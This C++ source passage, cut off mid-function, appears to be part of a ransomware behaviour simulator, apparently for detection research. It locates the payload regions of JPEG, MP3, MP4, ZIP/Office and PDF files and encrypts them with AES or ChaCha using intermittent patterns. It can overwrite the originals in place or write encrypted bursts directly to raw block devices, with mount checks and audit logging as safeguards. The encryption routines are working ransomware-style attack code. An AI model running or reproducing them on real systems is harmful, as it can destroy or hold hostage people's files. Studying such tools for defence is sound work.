// ---------- JPEG: scan data (SOS..EOI) ----------
static std::vector<Region> jpeg_windows(int fd, uint64_t size) {
    std::vector<Region> out; if (size<4) return out;
    std::vector<uint8_t> b = pread_all_into_vec(fd, size);
    if (!(b[0]==0xFF && b[1]==0xD8)) return out; // SOI
    uint64_t pos=2, sosDataStart=0;
    while (pos+4<=size && b[pos]==0xFF) {
        // skip fill bytes 0xFF
        while (pos<size && b[pos]==0xFF) pos++;
        if (pos>=size) break;
        uint8_t marker = b[pos++];
        if (marker==0xD9) break; // EOI
        if (marker==0xDA) { // SOS
            if (pos+2>size) break;
            uint16_t hdrLen = (uint16_t)b[pos]<<8 | b[pos+1];
            pos+=2;
            if (pos+hdrLen-2>size) break;
            pos += hdrLen-2;
            sosDataStart = pos;
            break;
        } else if ((marker>=0xD0 && marker<=0xD7) || marker==0x01) {
            // stand-alone markers, no length
            continue;
        } else {
            if (pos+2>size) break;
            uint16_t segLen = (uint16_t)b[pos]<<8 | b[pos+1];
            pos+=2+segLen-2;
        }
    }
    if (!sosDataStart) return out;
    // find last EOI
    uint64_t eoi=0;
    for (uint64_t i=size>2? size-2:0; i+1<size; --i) {
        if (b[i]==0xFF && b[i+1]==0xD9) { eoi = i; break; }
        if (i==0) break;
    }
    if (eoi> sosDataStart) out.push_back({sosDataStart, eoi});
    return out;
}

// ---------- MP3: after ID3v2, before optional ID3v1 ----------
static std::vector<Region> mp3_windows(int fd, uint64_t size) {
    std::vector<Region> out; if (size<10) return out;
    std::vector<uint8_t> b = pread_all_into_vec(fd, size);
    uint64_t start=0, end=size;
    if (size>=10 && b[0]=='I'&&b[1]=='D'&&b[2]=='3') {
        // syncsafe size at 6..9
        uint32_t ss = ((b[6]&0x7F)<<21)|((b[7]&0x7F)<<14)|((b[8]&0x7F)<<7)|(b[9]&0x7F);
        start = 10 + ss;
        if (b[5] & 0x10) start += 10; // footer present
        if (start>size) start=size;
    }
    if (size>=128 && b[size-128]=='T'&&b[size-127]=='A'&&b[size-126]=='G') {
        end = size-128;
    }
    if (end>start) out.push_back({start,end});
    return out;
}

// ---------- MP4: mdat payload(s) ----------
static std::vector<Region> mp4_windows(int fd, uint64_t size) {
    std::vector<Region> out; if (size<8) return out;
    uint64_t pos=0;
    auto read = [&](uint64_t off, void* dst, size_t n){ pread_exact(fd,dst,n,(off_t)off); };
    while (pos+8<=size) {
        uint8_t hdr[8]; read(pos,hdr,8);
        uint32_t sz = be32(hdr), typ = be32(hdr+4);
        uint64_t boxSize = sz, hdrSize=8;
        if (sz==1) { // extended size
            if (pos+16>size) break;
            uint8_t ext[8]; read(pos+8, ext, 8);
            boxSize = ((uint64_t)be32(ext)<<32) | be32(ext+4);
            hdrSize=16;
        } else if (sz==0) {
            boxSize = size - pos;
        }
        if (boxSize < hdrSize || pos+boxSize>size) break;
        if (typ == 0x6D646174 /* 'mdat' */) {
            out.push_back({pos+hdrSize, pos+boxSize});
        }
        pos += boxSize;
    }
    return out;
}

// ---------- ZIP/OOXML: entry data windows via Central Directory ----------
struct ZipEntry { uint32_t compSize=0, relOff=0; std::string name; uint16_t gpFlags=0, method=0; };
static bool zip_read_eocd(int fd, uint64_t size, uint32_t& cdirOff, uint32_t& cdirSize, uint16_t& nEntries) {
    // Search last 66 KiB for EOCD (0x06054b50)
    uint64_t maxRead = std::min<uint64_t>(size, 66000);
    std::vector<uint8_t> tail(maxRead);
    pread_exact(fd, tail.data(), maxRead, (off_t)(size-maxRead));
    for (int64_t i=(int64_t)maxRead-22; i>=0; --i) {
        if (tail[i]==0x50 && tail[i+1]==0x4b && tail[i+2]==0x05 && tail[i+3]==0x06) {
            const uint8_t* p = &tail[i];
            uint16_t total = le16(p+10);
            uint32_t sz    = le32(p+12);
            uint32_t off   = le32(p+16);
            cdirOff = off; cdirSize = sz; nEntries = total;
            return true;
        }
    }
    return false;
}
static std::vector<ZipEntry> zip_read_cdir(int fd, uint32_t cdirOff, uint32_t cdirSize, uint16_t nEntries) {
    std::vector<uint8_t> cd(cdirSize);
    pread_exact(fd, cd.data(), cdirSize, (off_t)cdirOff);
    std::vector<ZipEntry> out; out.reserve(nEntries);
    uint64_t pos=0;
    for (uint16_t i=0; i<nEntries && pos+46<=cd.size(); ++i) {
        if (!(cd[pos]==0x50 && cd[pos+1]==0x4b && cd[pos+2]==0x01 && cd[pos+3]==0x02)) break; // CEN
        const uint8_t* p = &cd[pos];
        uint16_t gp  = le16(p+8);
        uint16_t meth= le16(p+10);
        uint32_t csz = le32(p+20);
        uint16_t nlen= le16(p+28);
        uint16_t xlen= le16(p+30);
        uint16_t clen= le16(p+32);
        uint32_t lfh = le32(p+42);
        pos += 46;
        if (pos+nlen>cd.size()) break;
        std::string name((char*)&cd[pos], (char*)&cd[pos]+nlen);
	pos += nlen;
	if (pos + xlen + clen > cd.size()) break;
	pos+=xlen+clen;
        ZipEntry e; e.name=name; e.compSize=csz; e.relOff=lfh; e.gpFlags=gp; e.method=meth;
        out.push_back(std::move(e));
    }
    return out;
}
static bool zip_local_data_start(int fd, uint32_t lfhOff,
				 uint32_t& dataStart, uint32_t& dataEnd,
				 uint32_t compSize, uint64_t fileSize = 0) {
    uint8_t hdr[30];
    pread_exact(fd, hdr, 30, (off_t)lfhOff);
    if (!(hdr[0]==0x50 && hdr[1]==0x4b && hdr[2]==0x03 && hdr[3]==0x04)) return false;
    uint16_t nlen = le16(hdr+26), xlen = le16(hdr+28);
    uint64_t ds64 = (uint64_t)lfhOff + 30u + nlen + xlen;
    if (fileSize && ds64 > fileSize) return false;
    dataStart = lfhOff + 30 + nlen + xlen;
    dataEnd   = dataStart + compSize;
    return true;
}
static bool ooxml_is_scaffolding(const std::string& n) {
    if (n=="[Content_Types].xml") return true;
    if (n.rfind("_rels/",0)==0) return true;
    if (n.rfind("docProps/",0)==0) return true;
    return false;
}
static bool zip_common_meta(const std::string& n) {
    if (n=="[Content_Types].xml") return true;
    if (n.rfind("_rels/",0)==0) return true;
    if (n.rfind("docProps/",0)==0) return true;
    if (n.rfind("META-INF/",0)==0) return true;
    return false;
}
static bool ooxml_keep_for_ext(const std::string& ext, const std::string& name) {
    if (ext=="docx") return name.rfind("word/",0)==0 && !ooxml_is_scaffolding(name);
    if (ext=="pptx") return name.rfind("ppt/",0)==0  && !ooxml_is_scaffolding(name);
    if (ext=="xlsx") return name.rfind("xl/",0)==0   && !ooxml_is_scaffolding(name);
    return !zip_common_meta(name);
}
static std::vector<Region> zip_ooxml_windows(int fd, uint64_t size, const std::string& ext) {
    std::vector<Region> out;
    uint32_t off=0, sz=0; uint16_t n=0;
    if (!zip_read_eocd(fd, size, off, sz, n)) return out;
    // Remember the absolute Central Directory span so we never step on it.
    const uint64_t cdir_start = off;
    uint64_t cdir_end_lim   = (uint64_t)off + (uint64_t)sz;  // exclusive
    if (cdir_start > size) return out;
    if (cdir_end_lim > size) cdir_end_lim = size;
    auto ents = zip_read_cdir(fd, off, sz, n);

    for (auto& e: ents) {
        if (!ooxml_keep_for_ext(ext, e.name)) continue;
        if (e.compSize==0) continue;
        uint32_t s=0, eend=0;
        if (!zip_local_data_start(fd, e.relOff, s, eend, e.compSize, size)) continue;
	// Hard safety rails:
        uint64_t ds = s;
        uint64_t de = eend;
        if (de > size) de = size;
        // Never overlap the Central Directory or EOCD/comment:
        if (de > cdir_start) de = cdir_start;
        if (de > ds) out.push_back({ds, de});
    }
    return out;
}

// Return "data only" windows for regular ZIP files (PKZIP 2.x).
// We treat non-metadata entries as data and exclude:
//   - [Content_Types].xml, _rels/*, docProps/*, META-INF/*  (zip_common_meta)
// Windows are clamped to never overlap the Central Directory.
static std::vector<Region> zip_generic_windows(int fd, uint64_t size) {
    std::vector<Region> out;
    uint32_t cdirOff = 0, cdirSize = 0; uint16_t nEntries = 0;
    if (!zip_read_eocd(fd, size, cdirOff, cdirSize, nEntries)) return out;

    const uint64_t cdir_start = cdirOff;
    uint64_t cdir_end_lim   = (uint64_t)cdirOff + (uint64_t)cdirSize; // exclusive
    if (cdir_start > size) return out;
    if (cdir_end_lim > size) cdir_end_lim = size;

    auto ents = zip_read_cdir(fd, cdirOff, cdirSize, nEntries);
    for (const auto& e : ents) {
        // Skip "obvious metadata" entries
        if (zip_common_meta(e.name)) continue;

        // No data for empty entries
        if (e.compSize == 0) continue;

        uint32_t dataStart = 0, dataEnd = 0;
        if (!zip_local_data_start(fd, e.relOff, dataStart, dataEnd, e.compSize, size)) continue;

        // Clamp to file size, then to the Central Directory start
        uint64_t ds = dataStart;
        uint64_t de = dataEnd;
        if (de > size) de = size;
        if (de > cdir_start) de = cdir_start;

        if (de > ds) out.push_back({ ds, de });
    }
    return out;
}


// ---------- PDF: stream bodies ----------
static std::vector<Region> pdf_windows(int fd, uint64_t size) {
    std::vector<Region> out; if (size<10) return out;
    auto b = pread_all_into_vec(fd, size);
    auto find_from = [&](const char* pat, uint64_t from)->uint64_t {
        const char* s = pat;
        size_t L = std::strlen(pat);
        for (uint64_t i=from; i+L<=size; ++i) {
            if (std::memcmp(&b[i], s, L)==0) return i;
        }
        return (uint64_t)-1;
    };
    uint64_t pos=0;
    while (true) {
        uint64_t s = find_from("stream", pos);
        if (s==(uint64_t)-1) break;
        // require EOL after 'stream'
        uint64_t eol = s+6;
        if (eol<size && b[eol]==0x0D && eol+1<size && b[eol+1]==0x0A) eol+=2;
        else if (eol<size && (b[eol]==0x0A || b[eol]==0x0D)) eol+=1;
        else { pos = s+6; continue; }
        // try find /Length near before
        uint64_t dictStart = (s>2048)? s-2048 : 0;
        uint64_t lenPos = (uint64_t)-1;
        for (uint64_t i=s; i>dictStart+6; --i) {
            if (i>=7 && std::memcmp(&b[i-7], "/Length", 7)==0) { lenPos = i-7; break; }
        }
        uint64_t dataStart = eol;
        uint64_t dataEnd = 0;
        if (lenPos!=(uint64_t)-1) {
            // crude number parse
            uint64_t q = lenPos+7;
            while (q<size && (b[q]==' '||b[q]=='\t'||b[q]=='/')) q++;
            uint64_t r=q; while (r<size && std::isdigit(b[r])) r++;
            if (r>q) {
                uint64_t L=0; for (uint64_t i=q;i<r;i++) L = L*10 + (uint64_t)(b[i]-'0');
                dataEnd = std::min<uint64_t>(dataStart+L, size);
            }
        }
        if (!dataEnd) {
            // fallback search for endstream
            uint64_t ee = find_from("endstream", dataStart);
            if (ee==(uint64_t)-1) break;
            // trim possible EOLs before endstream
            uint64_t t=ee;
            while (t>dataStart && (b[t-1]==0x0D || b[t-1]==0x0A)) --t;
            dataEnd = t;
            pos = ee+9;
        } else {
            pos = dataEnd;
        }
        if (dataEnd>dataStart) out.push_back({dataStart, dataEnd});
    }
    return out;
}

// ---------- TXT: whole file ----------
static std::vector<Region> txt_windows(uint64_t size) {
    if (size==0) return {};
    return { {0, size} };
}

// ---------- Run tag builder (for human/dir naming) ----------
static std::string build_run_tag(const Config& cfg) {
    std::ostringstream oss;
    // core
    oss << cfg.attack << "+" << cfg.pattern << "+" << cfg.cipher;
    // toggles
    if (cfg.skip_metadata) oss << "+metaSkip";
    // sizes
    oss << "+cs" << cfg.chunk_size;
    if (cfg.plan_start_offset > 0) oss << "+off" << cfg.plan_start_offset;
    // pattern-specific
    if (cfg.pattern == "fast" || cfg.pattern == "skipstep" || cfg.pattern == "smart") {
        if (cfg.bytes) oss << "+bytes" << *cfg.bytes;
    }
    if (cfg.pattern == "skipstep") {
        if (cfg.skip) oss << "+skip" << *cfg.skip;
    }
    if (cfg.pattern == "smart") {
        if (cfg.frac) oss << "+frac" << *cfg.frac;
    }
    if (cfg.pattern == "animagus") {
        if (cfg.animagus_frac) oss << "+f" << *cfg.animagus_frac;
    }
    return oss.str();
}
 
// ---------- Emit a compact runinfo JSON next to the manifest ----------
static void write_runinfo_sidecar(const fs::path& manifestPath,
                                  const Config& cfg,
                                  const std::string& run_tag) {
    json runinfo;
    runinfo["schema"] = "persim-runinfo/v1";
    runinfo["run_id"] = cfg.run_id;
    runinfo["run_tag"] = run_tag;
    runinfo["attack"] = cfg.attack;
    runinfo["pattern"] = cfg.pattern;
    runinfo["cipher"] = cfg.cipher;
    runinfo["skip_metadata"] = cfg.skip_metadata;
    runinfo["chunk_size_bytes"] = (uint64_t)cfg.chunk_size;
    runinfo["plan_start_offset"] = (uint64_t)cfg.plan_start_offset;
    // include only present params
    json params = json::object();
    if (cfg.bytes) params["bytes"] = *cfg.bytes;
    if (cfg.skip) params["skip"] = *cfg.skip;
    if (cfg.frac) params["frac"] = *cfg.frac;
    if (cfg.animagus_frac) params["animagus_frac"] = *cfg.animagus_frac;
    runinfo["params"] = params;
    // also record dataset hashing mode and traversal bits that can affect results
    runinfo["dataset_hash_mode"] = cfg.dataset_hash_mode;
    runinfo["traversal"] = {
        {"follow_symlinks", cfg.follow_symlinks},
        {"max_depth", cfg.max_depth},
        {"dedupe_hardlinks", cfg.dedupe_hardlinks},
        {"preserve_sparse", cfg.preserve_sparse}
    };
 
    fs::path sidecar = manifestPath;
    sidecar.replace_filename("runinfo.json");
    if (sidecar.has_parent_path()) fs::create_directories(sidecar.parent_path());
    std::ofstream f(sidecar);
    f << runinfo.dump(2) << "\n";
}

// ---------- Dispatcher ----------
static std::vector<Region> data_windows_for_file(int fd, uint64_t size, const std::string& pathOrName) {
    std::string ext = lower_ext(pathOrName);
    if (ext=="txt")   return txt_windows(size);
    if (ext=="pdf")   return pdf_windows(fd, size);
    if (ext=="png")   return png_windows(fd, size);
    if (ext=="jpg" || ext=="jpeg") return jpeg_windows(fd, size);
    if (ext=="mp3")   return mp3_windows(fd, size);
    if (ext=="mp4" || ext=="mov") return mp4_windows(fd, size);
    if (ext=="docx" || ext=="pptx" || ext=="xlsx")
        return zip_ooxml_windows(fd, size, ext);
    if (ext=="zip")
        return zip_generic_windows(fd, size);
    // Fallback: entire file (caller will still apply start_offset and plan)
    if (size==0) return {};
    return { {0,size} };
}


// ---------- Helpers for writing ciphertexts out to the destination ------------
static int open_for_overwrite_inplace(const fs::path& p) {
    int fd = open(p.c_str(), O_RDWR | O_CLOEXEC | O_NOFOLLOW);
    if (fd < 0) die("open (in-place) failed: " + p.string());
    struct stat st{};
    if (fstat(fd, &st) != 0) { close(fd); die("fstat failed"); }
    if (!S_ISREG(st.st_mode)) { close(fd); die("not a regular file"); }
    return fd;
}

static int open_for_clone_dest(const fs::path& p) {
    // Destination must already exist (pre-copy). No O_TRUNC.
    int fd = open(p.c_str(), O_WRONLY | O_CLOEXEC | O_NOFOLLOW);
    if (fd < 0) die("open (clone dest) failed: " + p.string());
    struct stat st{};
    if (fstat(fd, &st) != 0) { close(fd); die("fstat failed"); }
    if (!S_ISREG(st.st_mode)) { close(fd); die("clone dest not a regular file"); }
    return fd;
}

static void pwrite_all(int fd, const void* buf, size_t n, off_t off) {
    const uint8_t* p = static_cast<const uint8_t*>(buf);
    size_t done = 0;
    while (done < n) {
        ssize_t w = pwrite(fd, p + done, n - done, off + done);
        if (w < 0) { if (errno == EINTR) continue; die("pwrite failed"); }
        if (w == 0) die("short pwrite");
        done += (size_t)w;
    }
}

struct BlockDevInfo {
    uint32_t logical_sector = 512;   // bytes
    uint32_t physical_sector = 512;  // bytes (may equal logical)
    uint64_t size_bytes = 0;         // total bytes
};

// Preconditions you should enforce before calling this:
// 1) It’s a block device (S_ISBLK); 2) it’s not mounted (you already have a check).
static int open_block_device_for_spray(const fs::path& devPath,
                                       BlockDevInfo* outInfo /* non-null */)
{
    // Hardened open: direct I/O, close-on-exec, refuse symlink on final component.
    // O_SYNC is optional but recommended if you later care about durability timing.
    int fd = ::open(devPath.c_str(),
                    O_WRONLY | O_DIRECT | O_CLOEXEC | O_NOFOLLOW /* | O_SYNC */);
    if (fd < 0) die("open(O_DIRECT) failed: " + devPath.string());

    // Verify it is a block device.
    struct stat st{};
    if (fstat(fd, &st) != 0) { ::close(fd); die("fstat failed on device"); }
    if (!S_ISBLK(st.st_mode)) { ::close(fd); die("not a block device: " + devPath.string()); }

    // Query sizes/alignment
    BlockDevInfo info;
    // Logical sector (required O_DIRECT alignment for offset & length; also often for buffer address)
    if (ioctl(fd, BLKSSZGET, &info.logical_sector) != 0) {
        ::close(fd);
        die("ioctl(BLKSSZGET) failed");
    }
    // Physical sector (optional; may be same as logical; good for bigger alignment)
#ifdef BLKPBSZGET
    if (ioctl(fd, BLKPBSZGET, &info.physical_sector) != 0) {
        info.physical_sector = info.logical_sector; // fallback
    }
#else
    info.physical_sector = info.logical_sector;
#endif
    // Total size in bytes
    if (ioctl(fd, BLKGETSIZE64, &info.size_bytes) != 0) {
        ::close(fd);
        die("ioctl(BLKGETSIZE64) failed");
    }

    *outInfo = info;
    return fd;
}

void* aligned_alloc_direct(size_t align, size_t bytes) {
    void* p = nullptr;
    if (posix_memalign(&p, align, bytes) != 0) die("posix_memalign failed");
    return p;
}

static inline bool is_aligned_ptr(const void* p, size_t a) {
    return (reinterpret_cast<uintptr_t>(p) % a) == 0;
}

static void pwrite_all_direct(int fd,
                              const void* buf,
                              size_t n,
                              off_t off,
                              size_t logical_sector_bytes) {
    if ((off  % (off_t)logical_sector_bytes) != 0)
        die("O_DIRECT offset not aligned");
    if ((n    % logical_sector_bytes) != 0)
        die("O_DIRECT length not aligned");
    if (!is_aligned_ptr(buf, logical_sector_bytes))
        die("O_DIRECT buffer address not aligned");

    const uint8_t* p = static_cast<const uint8_t*>(buf);
    size_t done = 0;
    while (done < n) {
        ssize_t w = ::pwrite(fd, p + done, n - done, off + (off_t)done);
        if (w < 0) {
            if (errno == EINTR) continue;
            if (errno == EAGAIN) continue; // not typical for block devs, but safe
            if (errno == EINVAL) {
                die("pwrite(O_DIRECT) EINVAL: check buffer/len/offset alignment");
            }
            die("pwrite(O_DIRECT) failed");
        }
        if (w == 0) die("short pwrite (w==0) on O_DIRECT");
        done += (size_t)w;
    }
}


// ---------- Encrypt a region in memory, streaming from file, and write ciphertext ----------

static void encrypt_region_stream(const Config& cfg,
                                  const FileEntry& fe,
                                  const Region& req,
                                  CipherKind kind,
                                  const std::array<uint8_t,32>& key,
                                  const std::string& run_id,
				  int input_pathfd,
                                  const std::string& outTarget,
                                  int out_pathfd,
                                  Audit* audit,
                                  Stats* stats,
                                  NullSink* nullSink,
                                  json& regionJson) {
    Region actual = req;
    if (kind==CipherKind::AES_CBC) {
        uint64_t len = actual.end - actual.start;
        actual.end = actual.start + (len/16)*16; // shrink
    }
    regionJson["requested"] = { {"start", req.start}, {"end", req.end} };
    regionJson["actual"]    = { {"start", actual.start}, {"end", actual.end} };
    if (actual.end <= actual.start) {
        regionJson["iv_or_nonce_hex"] = "";
        regionJson["ciphertext_digest"] = "sha256:";
        return;
    }

    auto H = derive_ctx_H(run_id, fe.relUtf8, actual.start, actual.end);
    uint8_t ctrIV[16], cbcIV[16], nonce12[12];
    std::string ivHex;
    if (kind==CipherKind::AES_CTR) {
        std::memcpy(ctrIV, H.data(), 12); std::memset(ctrIV+12, 0, 4);
        ivHex = hex(ctrIV,16);
    } else if (kind==CipherKind::AES_CBC) {
        std::memcpy(cbcIV, H.data(), 16);
        ivHex = hex(cbcIV,16);
    } else {
        std::memcpy(nonce12, H.data(), 12);
        ivHex = hex(nonce12,12);
    }
    regionJson["iv_or_nonce_hex"] = ivHex;

    //int fd = open(fe.absPath.c_str(), O_RDONLY | O_CLOEXEC | O_NOFOLLOW);
    //if (fd<0) die("open failed: " + fe.absPath.string());
    //struct stat stOpen{}; if (fstat(fd, &stOpen)!=0) { close(fd); die("fstat failed"); }

    AesCtrCtx aesCtr; AesCbcCtx aesCbc; ChaChaCtx cha;
    if (kind==CipherKind::AES_CTR)      aesCtr.init(key.data(), ctrIV);
    else if (kind==CipherKind::AES_CBC) aesCbc.init(key.data(), cbcIV);
    else                                cha.init(key.data(), nonce12);

    std::vector<uint8_t> inBuf(cfg.chunk_size), outBuf(cfg.chunk_size);
    Digest dig; dig.init();
    uint64_t cursor = actual.start;
    while (cursor < actual.end) {
        size_t nMax = (size_t)std::min<uint64_t>(cfg.chunk_size, actual.end - cursor);
        if (kind == CipherKind::AES_CBC) {
            nMax -= (nMax % 16);            // per-chunk multiple of 16
            if (nMax == 0) break;           // should not happen after region shrink, but safe
        }
        size_t n = nMax;
	
	pread_exact(input_pathfd, inBuf.data(), n, (off_t)cursor);
	
        if (kind==CipherKind::AES_CTR)      aesCtr.process(outBuf.data(), inBuf.data(), n);
        else if (kind==CipherKind::AES_CBC) aesCbc.process(outBuf.data(), inBuf.data(), n);
        else                                cha.process(outBuf.data(), inBuf.data(), n);

	// Write to output file here.
	pwrite_all(out_pathfd, outBuf.data(), n, (off_t)cursor);
	
        // Memory-only: digest the ciphertext
        dig.update(outBuf.data(), n);

        // Optional stats
        if (stats && stats->enabled) stats->total_bytes += n;

        // Optional audit: log this would-be write (offset = cursor)
        if (audit && audit->enabled) {
            json ev;
            ev["type"] = "file_chunk";
            ev["run_id"] = run_id;
            ev["path"] = fe.relUtf8;
            ev["out_target"] = outTarget;
            ev["cipher"] = cfg.cipher;
            ev["iv_or_nonce_hex"] = ivHex;
            ev["requested"] = { {"start", req.start}, {"end", req.end} };
            ev["actual"]    = { {"start", actual.start}, {"end", actual.end} };
            ev["chunk"]     = { {"file_offset", cursor}, {"length", n} };
            ev["ciphertext_sha256"] = "sha256:" + Digest::once(outBuf.data(), n);
            audit->log(ev);
        }

        // Optional: write ciphertext chunk to /dev/null for perf measurement
        if (nullSink && nullSink->enabled) {
            nullSink->write_all(outBuf.data(), n);
        }

        cursor += n;
    }
    regionJson["ciphertext_digest"] = "sha256:" + dig.finalHex();

}

// ---------- CLONE pre-copy (plain copy; no encryption writes) ----------

static void ensure_parent_dirs(const fs::path& p) {
    std::error_code ec;
    fs::create_directories(p.parent_path(), ec);
    if (ec) die("create_directories failed: " + p.parent_path().string());
}

static void copy_file_plain_preserve(const fs::path& src, const fs::path& dst) {
    int sfd = open(src.c_str(), O_RDONLY | O_CLOEXEC | O_NOFOLLOW);
    if (sfd<0) die("open src for copy failed: " + src.string());
    struct stat st{}; if (fstat(sfd, &st)!=0) { close(sfd); die("fstat src failed"); }

    ensure_parent_dirs(dst);
    mode_t mode = st.st_mode & 0777;
    int dfd = open(dst.c_str(), O_WRONLY | O_CREAT | O_TRUNC | O_CLOEXEC, mode);
    if (dfd<0) { close(sfd); die("open dst for copy failed: " + dst.string()); }

    const size_t BUF=1<<20;
    std::vector<uint8_t> buf(BUF);
    uint64_t left = (uint64_t)st.st_size;
    while (left>0) {
        size_t n=(size_t)std::min<uint64_t>(BUF,left);
        ssize_t r = read(sfd, buf.data(), n);
        if (r<=0) { close(sfd); close(dfd); die("read src during copy failed"); }
        ssize_t w = write(dfd, buf.data(), r);
        if (w!=r) { close(sfd); close(dfd); die("write dst during copy failed"); }
        left -= (uint64_t)r;
    }

#ifdef __linux__
    struct timespec ts[2];
    ts[0] = st.st_atim; ts[1] = st.st_mtim;
    if (futimens(dfd, ts)!=0) std::cerr << "warn: futimens failed on " << dst << "\n";
#endif
    if (fchmod(dfd, mode)!=0) std::cerr << "warn: fchmod failed on " << dst << "\n";
    if (fchown(dfd, st.st_uid, st.st_gid)!=0) std::cerr << "warn: fchown failed on " << dst << " (non-fatal)\n";

    close(dfd); close(sfd);
}

static void clone_tree_precopy(const Config& cfg, const std::vector<FileEntry>& entries) {
    if (!cfg.output_root) die("output_root required for clone");
    for (const auto& e : entries) {
        fs::path rel = fs::path(e.relUtf8);
        fs::path dstDir = cfg.output_root.value() / rel.parent_path();
        fs::path dst = dstDir / fs::path("cloned-" + fs::path(e.absPath).filename().string());
        copy_file_plain_preserve(e.absPath, dst);
    }
    std::cout << "Clone pre-copy completed into: " << cfg.output_root.value() << "\n";
}

// ---------- Direct/Spray helpers & checks ----------

struct SprayBurst { uint64_t start_block; uint64_t len_bytes; };

static std::vector<uint8_t> read_concat_source(const Config& cfg) {
    auto entries = enumerate_files(cfg.direct->input_dir, cfg);
    uint64_t total=0; for (auto& e: entries) total += e.size;
    std::vector<uint8_t> buf; buf.reserve((size_t)std::min<uint64_t>(total, 1ull<<31));
    std::vector<uint8_t> tmp(1<<20);
    for (auto& e: entries) {
        int fd = open(e.absPath.c_str(), O_RDONLY | O_CLOEXEC | O_NOFOLLOW);
        if (fd<0) die("open src for direct failed");
        uint64_t left = e.size;
        while (left>0) {
            size_t n = (size_t)std::min<uint64_t>(tmp.size(), left);
            ssize_t r = read(fd, tmp.data(), n);
            if (r<=0) { close(fd); die("read fail direct src"); }
            buf.insert(buf.end(), tmp.begin(), tmp.begin()+r);
            left -= (uint64_t)r;
        }
        close(fd);
    }
    return buf;
}

static bool device_is_block(const fs::path& dev, std::string& why) {
    struct stat st{};
    if (lstat(dev.c_str(), &st)!=0) { why = "lstat failed"; return false; }
    if (!S_ISBLK(st.st_mode)) { why = "not a block device"; return false; }
    return true;
}

static std::set<std::string> list_mounted_sources_realpaths() {
    std::set<std::string> srcs;
    std::ifstream f("/proc/self/mounts");
    std::string line;
    while (std::getline(f, line)) {
        if (line.empty()) continue;
        std::istringstream iss(line);
        std::string src, target, fstype, opts;
        if (!(iss >> src >> target >> fstype >> opts)) continue;
        std::error_code ec;
        fs::path rp = fs::weakly_canonical(src, ec);
        srcs.insert(rp.empty()? src : rp.string());
    }
    return srcs;
}

// Return true if 'mountBase' looks like a *partition* of 'devBase'.
//
// Rules:
// - If the base name ends with a digit (e.g. "nvme0n1", "mmcblk0", "loop1"),
//   partitions must be "base + 'p' + <digits>"  (nvme0n1p1, mmcblk0p1, loop1p1).
// - Otherwise (e.g. "sda"), partitions are "base + <digits>" (sda1).
static bool looks_like_child_partition(const std::string& devBase,
                                       const std::string& mountBase) {
    if (mountBase.rfind(devBase, 0) != 0) return false;
    if (mountBase.size() == devBase.size()) return true; // the device itself

    const bool endsWithDigit = !devBase.empty() &&
        std::isdigit(static_cast<unsigned char>(devBase.back()));
    const size_t i = devBase.size();

    if (endsWithDigit) {
        if (mountBase[i] != 'p') return false;
        if (i + 1 >= mountBase.size()) return false;
        for (size_t j = i + 1; j < mountBase.size(); ++j)
            if (!std::isdigit(static_cast<unsigned char>(mountBase[j]))) return false;
        return true;
    } else {
        for (size_t j = i; j < mountBase.size(); ++j)
            if (!std::isdigit(static_cast<unsigned char>(mountBase[j]))) return false;
        return true;
    }
}

static void assert_device_unmounted_for_spray(const fs::path& devicePath) {
    std::error_code ec;
    fs::path devReal = fs::weakly_canonical(devicePath, ec);
    if (ec) die("cannot canonicalize device path: " + devicePath.string());
    std::string why;
    if (!device_is_block(devReal, why)) die("device check failed: " + why + " (" + devReal.string() + ")");

    auto mounted = list_mounted_sources_realpaths();
    std::string devStr = devReal.string();
    std::string devBase = fs::path(devReal).filename().string();

    if (mounted.count(devStr)) die("device appears mounted: " + devStr);
    for (const auto& src : mounted) {
        std::string base = fs::path(src).filename().string();
        if (looks_like_child_partition(devBase, base)) {
            die("a partition of the target device appears mounted: " + src);
        }
    }

    std::cout << "Device mount check OK (not mounted): " << devStr << "\n";
}

// ---- Spray planning & simulation ----

static std::vector<SprayBurst> plan_spray_bursts(const Config& cfg,
						 const uint32_t logical_sector,
                                                 const std::string& run_id,
                                                 const PRNG& prng) {
    const auto& d = *cfg.direct;
    //uint64_t L = 512; // simulation; real executor would probe BLKSSZGET
    //if (d.spray_bytes % L != 0) die("spray.bytes must be multiple of 512");
    //uint64_t alignBlocks = L / BLOCK_SIZE_V1; if (alignBlocks==0) alignBlocks=1;
    uint64_t L = logical_sector;
    if (d.spray_bytes % L != 0) die("spray.bytes must be a multiple of the device logical sector size");
    uint64_t alignBlocks = L / BLOCK_SIZE_V1; if (alignBlocks==0) alignBlocks=1;

    std::vector<uint64_t> candidates;
    for (uint64_t b=d.range_start_block; b<d.range_end_block; ++b) {
        if (b % alignBlocks != 0) continue;
        uint64_t endByte = (b * BLOCK_SIZE_V1) + d.spray_bytes;
        uint64_t maxByte = (d.range_end_block * BLOCK_SIZE_V1);
        if (endByte <= maxByte) candidates.push_back(b);
    }
    if (candidates.size() < d.bursts) die("not enough placements for spray");

    std::string label = std::string("spray|") + cfg.direct->device.string();
    for (size_t i=candidates.size()-1; i>0; --i) {
        uint64_t j = prng.uniform(run_id, label, i+1);
        std::swap(candidates[i], candidates[(size_t)j]);
    }
    std::vector<SprayBurst> bursts; bursts.reserve((size_t)d.bursts);
    for (uint64_t b : candidates) {
        if (bursts.size() == d.bursts) break;
        uint64_t startByte = b * BLOCK_SIZE_V1;
        uint64_t endByte   = startByte + d.spray_bytes;
        bool overlaps=false;
        for (auto& s: bursts) {
            uint64_t sb = s.start_block * BLOCK_SIZE_V1;
            uint64_t eb = sb + s.len_bytes;
            if (!(endByte <= sb || startByte >= eb)) { overlaps=true; break; }
        }
        if (!overlaps) bursts.push_back({b, d.spray_bytes});
    }
    if (bursts.size() != d.bursts) die("could not place all bursts without overlap");
    return bursts;
}

static void simulate_spray_encrypt(const Config& cfg,
                                   const std::vector<uint8_t>& sourceConcat,
                                   const std::vector<SprayBurst>& bursts,
                                   const std::string& run_id,
                                   const std::array<uint8_t,32>& key,
                                   CipherKind kind,
                                   int device_pathfd,
				   BlockDevInfo bdi,
                                   Audit* audit,
                                   Stats* stats,
                                   NullSink* nullSink,
                                   json& manifest) {
    size_t srcNeed = 0; for (auto& b: bursts) srcNeed += (size_t)b.len_bytes;
    if (sourceConcat.size() < srcNeed) die("insufficient source bytes for spray (per spec, error)");

    size_t srcOff = 0;
    for (auto& b: bursts) {
        uint64_t startByte = b.start_block * BLOCK_SIZE_V1;
        uint64_t burstLen  = (kind==CipherKind::AES_CBC) ? ((b.len_bytes/16)*16) : b.len_bytes;
	size_t sec = bdi.logical_sector;
	if (kind == CipherKind::AES_CBC) {
